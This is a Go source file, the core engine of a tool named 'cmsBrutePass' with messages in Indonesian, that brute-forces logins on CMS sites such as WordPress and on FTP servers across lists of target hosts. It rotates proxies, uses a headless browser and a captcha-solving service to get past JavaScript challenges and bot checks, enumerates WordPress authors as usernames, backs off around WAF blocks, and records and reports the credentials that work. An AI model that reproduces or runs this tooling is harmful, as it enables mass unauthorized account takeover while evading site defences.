package main

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"os"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

type RateLimiter struct {
	mu   sync.Mutex
	rate float64
	next time.Time
}

func (l *RateLimiter) Wait(ctx context.Context) {
	if l == nil || l.rate <= 0 {
		return
	}
	l.mu.Lock()
	now := time.Now()
	wait := time.Duration(0)
	if l.next.After(now) {
		wait = l.next.Sub(now)
		l.next = l.next.Add(time.Duration(float64(time.Second) / l.rate))
	} else {
		l.next = now.Add(time.Duration(float64(time.Second) / l.rate))
	}
	l.mu.Unlock()
	if wait > 0 {
		select {
		case <-time.After(wait):
		case <-ctx.Done():
		}
	}
}

type HostState struct {
	mu            sync.Mutex
	Target        Target
	NormURL       string
	CMS           string
	stopCh        chan struct{}
	stopOnce      sync.Once
	Blocked       bool
	Good          bool
	BlockedStreak int
	CooldownUntil time.Time
	Attempts      int64
	GoodCreds     []GoodCred
	Error         string
}

type GoodCred struct {
	Login    string
	Password string
	Detail   string
}

func newHostState(t Target) *HostState {
	return &HostState{Target: t, stopCh: make(chan struct{})}
}

func (h *HostState) Stop() {
	h.stopOnce.Do(func() { close(h.stopCh) })
}

func (h *HostState) Stopped() bool {
	select {
	case <-h.stopCh:
		return true
	default:
		return false
	}
}

func (h *HostState) penalize(delay float64, threshold int) {
	h.mu.Lock()
	defer h.mu.Unlock()
	h.BlockedStreak++
	if delay < 0.2 {
		delay = 0.2
	}
	h.CooldownUntil = time.Now().Add(time.Duration(delay * float64(time.Second)))
	if h.BlockedStreak >= threshold {
		h.Blocked = true
		h.Stop()
	}
}

func (h *HostState) setError(msg string) {
	h.mu.Lock()
	h.Error = msg
	h.mu.Unlock()
}

func (h *HostState) resetStreak() {
	h.mu.Lock()
	h.BlockedStreak = 0
	h.mu.Unlock()
}

type credSource struct {
	mu   sync.Mutex
	next func() (string, string, bool)
}

func (c *credSource) Next() (Credential, bool) {
	c.mu.Lock()
	defer c.mu.Unlock()
	l, p, ok := c.next()
	if !ok {
		return Credential{}, false
	}
	return Credential{Login: l, Password: p}, true
}

type Engine struct {
	cfg           *Config
	mu            sync.Mutex
	stats         Stats
	store         *Store
	sem           chan struct{}
	limiter       *RateLimiter
	proxyPool     *ProxyPool
	hostStates    []*HostState
	resumeDone    map[string]bool
	browser       *BrowserSession
	browserFailed bool
	browserMu     sync.Mutex
	solver        captchaSolver
	paused        atomic.Bool
	cancel        context.CancelFunc
	OnLog         func(string)
	OnProgress    func()
	started       time.Time
}

func NewEngine(cfg *Config) *Engine {
	e := &Engine{cfg: cfg, resumeDone: map[string]bool{}, started: time.Now()}
	e.stats.Started = time.Now()
	return e
}

func (e *Engine) Pause()  { e.paused.Store(true) }
func (e *Engine) Resume() { e.paused.Store(false) }
func (e *Engine) Stop() {
	if e.cancel != nil {
		e.cancel()
	}
}

func (e *Engine) Stats() Stats {
	e.mu.Lock()
	defer e.mu.Unlock()
	s := e.stats
	s.ProxiesCount = 0
	if e.proxyPool != nil {
		s.ProxiesCount = e.proxyPool.Len()
	}
	return s
}

func (e *Engine) addStats(f func(*Stats)) {
	e.mu.Lock()
	f(&e.stats)
	e.mu.Unlock()
	if e.OnProgress != nil {
		e.OnProgress()
	}
}

func (e *Engine) log(msg string) {
	line := fmt.Sprintf("[%s] %s", nowStr(), msg)
	if e.store != nil {
		e.store.writeRawLog(line)
	}
	if !e.cfg.Quiet {
		fmt.Println(line)
	}
	if e.OnLog != nil {
		e.OnLog(line)
	}
}

func (e *Engine) emit(msg string) {
	line := fmt.Sprintf("[%s] %s", nowStr(), msg)
	if e.store != nil {
		e.store.writeRawLog(line)
	}
	if !e.cfg.Quiet {
		fmt.Println(msg)
	}
	if e.OnLog != nil {
		e.OnLog(line)
	}
}

func (e *Engine) waitPause(ctx context.Context) bool {
	for e.paused.Load() {
		select {
		case <-ctx.Done():
			return false
		case <-time.After(150 * time.Millisecond):
		}
	}
	return ctx.Err() == nil
}

// loadTOTPMap reads URL<TAB>SECRET lines ("*" = global).
func loadTOTPMap(path string) map[string]string {
	out := map[string]string{}
	if path == "" {
		return out
	}
	for _, ln := range readLines(path) {
		parts := strings.Fields(ln)
		if len(parts) >= 2 {
			out[strings.TrimRight(parts[0], "/")] = parts[1]
			out[parts[0]] = parts[1]
		}
	}
	return out
}

func (e *Engine) setupProxies(ctx context.Context) {
	cfg := e.cfg
	if !cfg.UseProxies {
		return
	}
	lines := loadProxyLines(cfg.ProxiesFile)
	if cfg.ProxyUpdate && cfg.ProxyLink != "" {
		cl := &http.Client{Timeout: 15 * time.Second}
		if req, err := http.NewRequestWithContext(ctx, "GET", cfg.ProxyLink, nil); err == nil {
			if resp, err := cl.Do(req); err == nil {
				body, _ := io.ReadAll(io.LimitReader(resp.Body, 16*1024*1024))
				resp.Body.Close()
				if resp.StatusCode == 200 {
					extra := []string{}
					for _, ln := range strings.Split(string(body), "\n") {
						ln = strings.TrimSpace(ln)
						if ln != "" {
							extra = append(extra, ln)
						}
					}
					lines = append(extra, lines...)
					_ = os.WriteFile(cfg.ProxiesFile, []byte(strings.Join(extra, "\n")+"\n"), 0o644)
				}
			}
		}
	}
	seen := map[string]bool{}
	urls := []string{}
	for _, ln := range lines {
		u := parseProxyLine(ln, cfg.ProxyType)
		if u != "" && !seen[u] {
			seen[u] = true
			urls = append(urls, u)
		}
	}
	e.proxyPool = newProxyPool(urls)
	e.addStats(func(s *Stats) { s.ProxiesCount = len(urls) })
	if cfg.ProxyCheck && len(urls) > 0 {
		conc := len(urls)
		if conc > 100 {
			conc = 100
		}
		if conc < 10 {
			conc = 10
		}
		alive, total := checkProxies(ctx, e.proxyPool, cfg, cfg.ProxyCheckerURL, conc)
		e.addStats(func(s *Stats) { s.ProxyCheckCnt = total })
		e.emit(fmt.Sprintf("[proxy] alive %d/%d", alive, total))
	}
}

func (e *Engine) Run(parent context.Context) error {
	cfg := e.cfg
	ctx, cancel := context.WithCancel(parent)
	e.cancel = cancel
	defer cancel()

	targets := loadTargetsExt(cfg.LinksFile)
	if len(targets) == 0 {
		return fmt.Errorf("tidak ada target di %s", cfg.LinksFile)
	}
	totpMap := loadTOTPMap(cfg.TOTPFile)
	for i := range targets {
		t := &targets[i]
		if t.Opts == nil {
			t.Opts = map[string]string{}
		}
		if t.Opts["totp"] == "" {
			if sec := totpMap[t.URL]; sec != "" {
				t.Opts["totp"] = sec
			} else if sec := totpMap[strings.TrimRight(t.URL, "/")]; sec != "" {
				t.Opts["totp"] = sec
			} else if sec := totpMap["*"]; sec != "" {
				t.Opts["totp"] = sec
			}
		}
		cms := t.Opts["cms"]
		if cms == "" {
			cms = cfg.ForcedCMS
		}
		if cms != "" {
			t.URL = normalizeTargetURL(t.URL, cms)
		}
	}
	e.addStats(func(s *Stats) {
		s.HostsTotal = len(targets)
		s.LinksQueue = len(targets)
	})
	if cfg.Resume && cfg.StateFile != "" {
		e.resumeDone = loadResume(cfg.StateFile)
	}
	if cfg.DryRun {
		return nil
	}
	st, err := openStore(cfg)
	if err != nil {
		return err
	}
	e.store = st
	defer e.store.close()

	e.sem = make(chan struct{}, maxInt(1, cfg.GlobalConcurrency))
	e.limiter = &RateLimiter{rate: cfg.Rate}
	e.solver = makeSolver(cfg.CaptchaProvider, cfg.CaptchaAPIKey, cfg.CaptchaAPIURL)

	e.setupProxies(ctx)

	e.emit(fmt.Sprintf("[*] cmsBrutePass Go | target=%d | cms=%s | global_conc=%d host_conc=%d rate=%v/s browser=%s",
		len(targets), cmsList(cfg), cfg.GlobalConcurrency, cfg.HostConcurrency, cfg.Rate, cfg.Browser))

	var wg sync.WaitGroup
	for _, t := range targets {
		wg.Add(1)
		go func(tg Target) {
			defer wg.Done()
			e.runHost(ctx, tg)
		}(t)
	}
	done := make(chan struct{})
	go func() {
		ticker := time.NewTicker(1 * time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-done:
				return
			case <-ticker.C:
				if e.store != nil {
					e.store.flush()
				}
			}
		}
	}()
	wg.Wait()
	close(done)
	if e.store != nil {
		e.store.flush()
	}
	if e.browser != nil {
		e.browser.Close()
		e.browser = nil
	}
	return nil
}

func cmsList(cfg *Config) string {
	if cfg.ForcedCMS != "" {
		return cfg.ForcedCMS
	}
	return strings.Join(cfg.EnabledCMS, ",")
}

func maxInt(a, b int) int {
	if a > b {
		return a
	}
	return b
}

func (e *Engine) runHost(ctx context.Context, target Target) {
	cfg := e.cfg
	key := target.URL
	if e.resumeDone[key] {
		e.addStats(func(s *Stats) { s.HostsDone++; s.LinksChecked++ })
		return
	}
	state := newHostState(target)
	e.mu.Lock()
	e.hostStates = append(e.hostStates, state)
	e.mu.Unlock()

	defer func() {
		e.addStats(func(s *Stats) {
			s.HostsDone++
			s.LinksChecked++
			if state.Blocked {
				s.HostsBlocked++
			}
			if s.LinksQueue > 0 {
				s.LinksQueue--
			}
		})
		if cfg.StateFile != "" {
			e.mu.Lock()
			e.resumeDone[key] = true
			saveResume(cfg.StateFile, e.resumeDone)
			e.mu.Unlock()
		}
		if state.Good {
			e.emit(fmt.Sprintf("[+] %s [%s] GOOD: %v", target.URL, state.CMS, state.GoodCreds))
		} else if state.Error != "" {
			e.emit(fmt.Sprintf("[-] %s: %s", target.URL, state.Error))
		} else if state.Blocked {
			e.emit(fmt.Sprintf("[!] %s: diblokir (rate limit/WAF), dilewati", target.URL))
		} else {
			e.emit(fmt.Sprintf("[ ] %s selesai tanpa hasil (%d percobaan)", target.URL, atomic.LoadInt64(&state.Attempts)))
		}
	}()

	isFTP := strings.HasPrefix(strings.ToLower(target.URL), "ftp://")
	useBrowser := cfg.Browser == "always" || target.Opts["cms"] == "browser" || cfg.ForcedCMS == "browser"

	proxyURL := ""
	if e.proxyPool != nil && e.proxyPool.Len() > 0 {
		proxyURL = e.proxyPool.Acquire()
	}
	var client *Client
	var err error
	if !useBrowser {
		client, err = newHTTPClient(cfg, proxyURL)
		if err != nil {
			state.setError("client error: " + err.Error())
			return
		}
	}

	if !isFTP && !useBrowser {
		r, err := client.Get(ctx, target.URL, nil)
		if err != nil {
			state.setError("connect failed")
			e.addStats(func(s *Stats) { s.Errors++ })
			e.log(fmt.Sprintf("CONNECT-FAIL %s: %v", target.URL, err))
			return
		}
		if marker := jsChallengeMarker(r.Body); marker != "" {
			if cfg.Browser == "auto" {
				useBrowser = true
				e.log(fmt.Sprintf("JS-CHALLENGE %s: %s -> fallback browser", target.URL, marker))
			} else if cfg.Browser == "off" {
				state.setError("js challenge (" + marker + "); aktifkan --browser")
				e.log(fmt.Sprintf("JS-CHALLENGE %s: %s", target.URL, marker))
				return
			}
		}
	}

	var firstPrep *Prepared
	if useBrowser {
		e.browserMu.Lock()
		defer e.browserMu.Unlock()
		bs := e.ensureBrowser()
		if bs == nil {
			state.setError("browser tidak tersedia (Chrome/Edge/Chromium tidak ditemukan)")
			return
		}
		state.CMS = "browser"
		state.NormURL = target.URL
		bm := newBrowserModule(bs, e.solver, cfg)
		e.configureModule(bm, target)
		prep, err := bm.Prepare(ctx, nil, target.URL)
		if err != nil {
			var blocked *ModuleBlocked
			var unsup *ModuleUnsupported
			if errors.As(err, &blocked) {
				state.setError("blocked saat deteksi: " + blocked.Detail)
				state.Blocked = true
			} else if errors.As(err, &unsup) {
				state.setError(unsup.Detail)
				e.log("BROWSER-UNSUPPORTED " + target.URL + ": " + unsup.Detail)
			} else {
				state.setError(err.Error())
			}
			bm.Close()
			return
		}
		firstPrep = prep
		bm.Close()
	} else {
		detected, prep, detail := e.detectModule(ctx, client, state)
		if !detected {
			if detail != "" {
				state.setError(detail)
			}
			e.log(fmt.Sprintf("UNSUPPORTED %s: %s", target.URL, state.Error))
			if e.proxyPool != nil && proxyURL != "" {
				e.proxyPool.Report(proxyURL, false, 0)
			}
			return
		}
		firstPrep = prep
	}

	e.addStats(func(s *Stats) { s.HostsActive++ })
	defer e.addStats(func(s *Stats) {
		if s.HostsActive > 0 {
			s.HostsActive--
		}
	})

	ctxMap := hostCtx(target.URL)
	loginList := iterLogins(cfg.LoginsFile, ctxMap, target.Logins)
	if cfg.WPAuthor && state.CMS == "wordpress" {
		authors := enumerateAuthors(ctx, client, target.URL, cfg.WPAuthorMax)
		newAuth := []string{}
		for _, a := range authors {
			if a == "" {
				continue
			}
			exists := false
			for _, l := range loginList {
				if l == a {
					exists = true
					break
				}
			}
			if !exists {
				newAuth = append(newAuth, a)
			}
			if e.store != nil {
				e.store.WPLogin(target.URL, a)
			}
		}
		if len(newAuth) > 0 {
			loginList = append(newAuth, loginList...)
			e.addStats(func(s *Stats) { s.AdminLogins += len(newAuth) })
			e.emit(fmt.Sprintf("[WP] %s: author ditemukan %v", target.URL, newAuth))
		}
	}
	if len(loginList) == 0 {
		state.setError("tidak ada login di wordlist")
		return
	}
	cs := &credSource{next: credentialStream(loginList, cfg.PasswordsFile, ctxMap, cfg.BruteMethod, cfg.ReadFromLine)}
	sessions := cfg.HostConcurrency
	if sessions < 1 {
		sessions = 1
	}
	if state.CMS == "browser" {
		sessions = 1 // satu halaman Chromium per host (mode browser lambat, hindari proses ganda)
	}
	var swg sync.WaitGroup
	for i := 0; i < sessions; i++ {
		swg.Add(1)
		go func(idx int) {
			defer swg.Done()
			e.runSession(ctx, state, cs, idx, firstPrep, proxyURL)
		}(i)
	}
	swg.Wait()
}

func (e *Engine) configureModule(m Module, target Target) {
	opts := target.Opts
	if opts == nil {
		opts = map[string]string{}
	}
	totp := opts["totp"]
	if totp == "" {
		totp = e.cfg.TOTPSecret
	}
	otp := opts["otp"]
	if otp == "" {
		otp = e.cfg.OTPCode
	}
	m.SetAuth(totp, otp)
	if fm, ok := m.(*FtpModule); ok {
		fm.TLS = e.cfg.FTPTLS
		fm.Timeout = time.Duration(e.cfg.ConnectTimeout) * time.Second
		fm.VerifyTLS = e.cfg.VerifyTLS
	}
}

func (e *Engine) detectModule(ctx context.Context, client *Client, state *HostState) (bool, *Prepared, string) {
	cfg := e.cfg
	rawURL := state.Target.URL
	cands := []string{}
	if strings.HasPrefix(strings.ToLower(rawURL), "ftp://") {
		ok := false
		for _, en := range cfg.EnabledCMS {
			if canonicalCMS(en) == "ftp" {
				ok = true
			}
		}
		if ok || cfg.ForcedCMS == "ftp" {
			cands = []string{"ftp"}
		}
	} else if state.Target.Opts["cms"] != "" {
		cands = []string{canonicalCMS(state.Target.Opts["cms"])}
	} else if cfg.ForcedCMS != "" {
		cands = []string{canonicalCMS(cfg.ForcedCMS)}
	} else {
		cands = hintOrder(rawURL, cfg.EnabledCMS)
	}
	detail := ""
	for _, cms := range cands {
		if cms == "ftp" && !strings.HasPrefix(strings.ToLower(rawURL), "ftp://") &&
			state.Target.Opts["cms"] != "ftp" && cfg.ForcedCMS != "ftp" {
			continue
		}
		m, ok := newModule(cms)
		if !ok {
			continue
		}
		e.configureModule(m, state.Target)
		norm := normalizeTargetURL(rawURL, cms)
		prep, err := m.Prepare(ctx, client, norm)
		if err != nil {
			var blocked *ModuleBlocked
			var unsup *ModuleUnsupported
			if errors.As(err, &blocked) {
				state.Error = "blocked saat deteksi: " + blocked.Detail
				state.Blocked = true
				return false, nil, state.Error
			}
			if errors.As(err, &unsup) {
				detail = unsup.Detail
				continue
			}
			continue
		}
		state.CMS = cms
		state.NormURL = norm
		return true, prep, ""
	}
	if detail == "" {
		detail = "modul tidak cocok"
	}
	return false, nil, detail
}

func (e *Engine) runSession(ctx context.Context, state *HostState, cs *credSource, idx int, firstPrep *Prepared, proxyURL string) {
	cfg := e.cfg
	isBrowser := state.CMS == "browser"
	var m Module
	var client *Client
	var prep *Prepared

	if isBrowser {
		bs := e.ensureBrowser()
		if bs == nil {
			return
		}
		bm := newBrowserModule(bs, e.solver, cfg)
		e.configureModule(bm, state.Target)
		m = bm
		defer bm.Close()
		if idx == 0 && firstPrep != nil {
			prep = firstPrep
		} else {
			p, err := e.prepareWithRetry(ctx, state, m, nil)
			if err != nil || p == nil {
				return
			}
			prep = p
		}
	} else {
		var ok bool
		m, ok = newModule(state.CMS)
		if !ok {
			return
		}
		e.configureModule(m, state.Target)
		isFTP := state.CMS == "ftp"
		if !isFTP {
			var err error
			client, err = newHTTPClient(cfg, proxyURL)
			if err != nil {
				return
			}
		}
		if idx == 0 && firstPrep != nil {
			prep = firstPrep
		} else {
			p, err := e.prepareWithRetry(ctx, state, m, client)
			if err != nil || p == nil {
				return
			}
			prep = p
		}
	}

	for {
		if ctx.Err() != nil || state.Stopped() {
			return
		}
		if !e.waitPause(ctx) {
			return
		}
		if cfg.MaxPerHost > 0 && int(atomic.LoadInt64(&state.Attempts)) >= cfg.MaxPerHost {
			state.Stop()
			return
		}
		cred, ok := cs.Next()
		if !ok {
			return
		}
		outcome, newPrep := e.attemptWithRetries(ctx, state, m, client, prep, cred)
		if newPrep != nil {
			prep = newPrep
		}
		if outcome.Kind == KindError && outcome.Detail == "stopped" {
			return
		}
		atomic.AddInt64(&state.Attempts, 1)
		e.addStats(func(s *Stats) { s.Attempts++ })

		switch outcome.Kind {
		case KindGood:
			e.addStats(func(s *Stats) { s.Good++ })
			state.mu.Lock()
			state.Good = true
			state.BlockedStreak = 0
			state.GoodCreds = append(state.GoodCreds, GoodCred{cred.Login, cred.Password, outcome.Detail})
			state.mu.Unlock()
			if e.store != nil {
				e.store.Good(state.Target.URL, cred.Login, cred.Password, state.CMS, outcome.Detail)
			}
			reportGood(ctx, cfg, state.Target.URL, cred.Login, cred.Password, state.CMS)
			if cfg.StopOnFirstGood {
				state.Stop()
				return
			}
		case KindBad:
			e.addStats(func(s *Stats) { s.Bad++ })
			state.resetStreak()
			if e.store != nil {
				e.store.Bad(state.Target.URL, cred.Login, cred.Password, state.CMS, outcome.Detail)
			}
		case KindOTP:
			e.addStats(func(s *Stats) { s.Errors++ })
			state.setError(outcome.Detail)
			if e.store != nil {
				e.store.Error(state.Target.URL, cred.Login, cred.Password, state.CMS, outcome.Detail)
			}
			state.Stop()
			return
		case KindBlocked:
			state.mu.Lock()
			blocked := state.Blocked
			state.mu.Unlock()
			if e.store != nil {
				e.store.Blocked(state.Target.URL, cred.Login, cred.Password, state.CMS, outcome.Detail)
			}
			if blocked {
				return
			}
		default:
			e.addStats(func(s *Stats) { s.Errors++ })
			if e.store != nil {
				e.store.Error(state.Target.URL, cred.Login, cred.Password, state.CMS, outcome.Detail)
				if cfg.BadOnError {
					e.store.Bad(state.Target.URL, cred.Login, cred.Password, state.CMS, outcome.Detail)
					e.addStats(func(s *Stats) { s.Bad++ })
				}
			}
			if strings.HasPrefix(outcome.Detail, "http error") && e.proxyPool != nil && proxyURL != "" {
				e.proxyPool.Report(proxyURL, false, 0)
			}
		}
	}
}

func (e *Engine) prepareWithRetry(ctx context.Context, state *HostState, m Module, client *Client) (*Prepared, error) {
	cfg := e.cfg
	var lastErr error
	for attempt := 0; attempt < 5; attempt++ {
		if ctx.Err() != nil || state.Stopped() {
			return nil, context.Canceled
		}
		prep, err := m.Prepare(ctx, client, state.NormURL)
		if err == nil {
			return prep, nil
		}
		lastErr = err
		var blocked *ModuleBlocked
		var unsup *ModuleUnsupported
		if errors.As(err, &blocked) {
			delay := blocked.RetryAfter
			if delay == 0 {
				delay = 3
			}
			state.penalize(delay, cfg.BlockThreshold)
			sl := delay
			if sl > 5 {
				sl = 5
			}
			select {
			case <-time.After(time.Duration(sl * float64(time.Second))):
			case <-ctx.Done():
				return nil, ctx.Err()
			}
			continue
		}
		if errors.As(err, &unsup) {
			state.setError(unsup.Detail)
			return nil, err
		}
		var he *HTTPError
		if errors.As(err, &he) {
			select {
			case <-time.After(time.Duration(attempt+1) * 300 * time.Millisecond):
			case <-ctx.Done():
				return nil, ctx.Err()
			}
			continue
		}
		select {
		case <-time.After(200 * time.Millisecond):
		case <-ctx.Done():
			return nil, ctx.Err()
		}
	}
	return nil, lastErr
}

func (e *Engine) attemptWithRetries(ctx context.Context, state *HostState, m Module, client *Client, prep *Prepared, cred Credential) (Outcome, *Prepared) {
	cfg := e.cfg
	tokenRetried := false
	blockRetries := 0
	netRetries := 0
	for {
		if ctx.Err() != nil || state.Stopped() {
			return Err("stopped"), prep
		}
		if !e.waitPause(ctx) {
			return Err("stopped"), prep
		}
		state.mu.Lock()
		cu := state.CooldownUntil
		state.mu.Unlock()
		if cu.After(time.Now()) {
			d := time.Until(cu)
			if d > 10*time.Second {
				d = 10 * time.Second
			}
			select {
			case <-time.After(d):
			case <-ctx.Done():
				return Err("stopped"), prep
			}
		}
		e.limiter.Wait(ctx)
		select {
		case e.sem <- struct{}{}:
		case <-ctx.Done():
			return Err("stopped"), prep
		}
		if state.Stopped() {
			<-e.sem
			return Err("stopped"), prep
		}
		outcome := m.Attempt(ctx, client, prep, cred.Login, cred.Password)
		<-e.sem
		e.addStats(func(s *Stats) { s.Requests++ })

		if outcome.Kind == KindToken && !tokenRetried {
			tokenRetried = true
			e.addStats(func(s *Stats) { s.TokenRefresh++ })
			if np, err := m.Prepare(ctx, client, state.NormURL); err == nil && np != nil {
				prep = np
			}
			continue
		}
		if outcome.Kind == KindBlocked {
			e.addStats(func(s *Stats) { s.Blocked++ })
			delay := outcome.RetryAfter
			if delay <= 0 {
				delay = 1.5 * float64(int(1)<<uint(blockRetries))
				if delay > 15 {
					delay = 15
				}
			}
			state.penalize(delay, cfg.BlockThreshold)
			blockRetries++
			state.mu.Lock()
			blocked := state.Blocked
			state.mu.Unlock()
			if blocked || blockRetries > cfg.MaxBlockRetries {
				return outcome, prep
			}
			continue
		}
		if outcome.Kind == KindError && netRetries < cfg.MaxRetries {
			netRetries++
			back := 0.25 * float64(int(1)<<uint(netRetries)) * (0.5 + rand.Float64())
			select {
			case <-time.After(time.Duration(back * float64(time.Second))):
			case <-ctx.Done():
				return Err("stopped"), prep
			}
			continue
		}
		if outcome.Kind != KindError && outcome.Kind != KindBlocked {
			state.resetStreak()
		}
		return outcome, prep
	}
}

// ensureBrowser lazily starts a Chrome/Edge DevTools session.
func (e *Engine) ensureBrowser() *BrowserSession {
	if e.browser != nil {
		return e.browser
	}
	if e.browserFailed || e.cfg.Browser == "off" {
		return nil
	}
	bs, err := newBrowserSession(e.cfg.BrowserHeadless, e.cfg.VerifyTLS,
		time.Duration(e.cfg.BrowserTimeout*float64(time.Second)))
	if err != nil {
		e.browserFailed = true
		e.log("BROWSER-UNAVAILABLE: " + err.Error())
		return nil
	}
	e.browser = bs
	return bs
}

func (e *Engine) HostStates() []*HostState {
	e.mu.Lock()
	defer e.mu.Unlock()
	out := make([]*HostState, len(e.hostStates))
	copy(out, e.hostStates)
	return out
}

// json helper for CLI dry-run output etc.
func mustJSON(v any) string {
	b, _ := json.Marshal(v)
	return string(b)
}
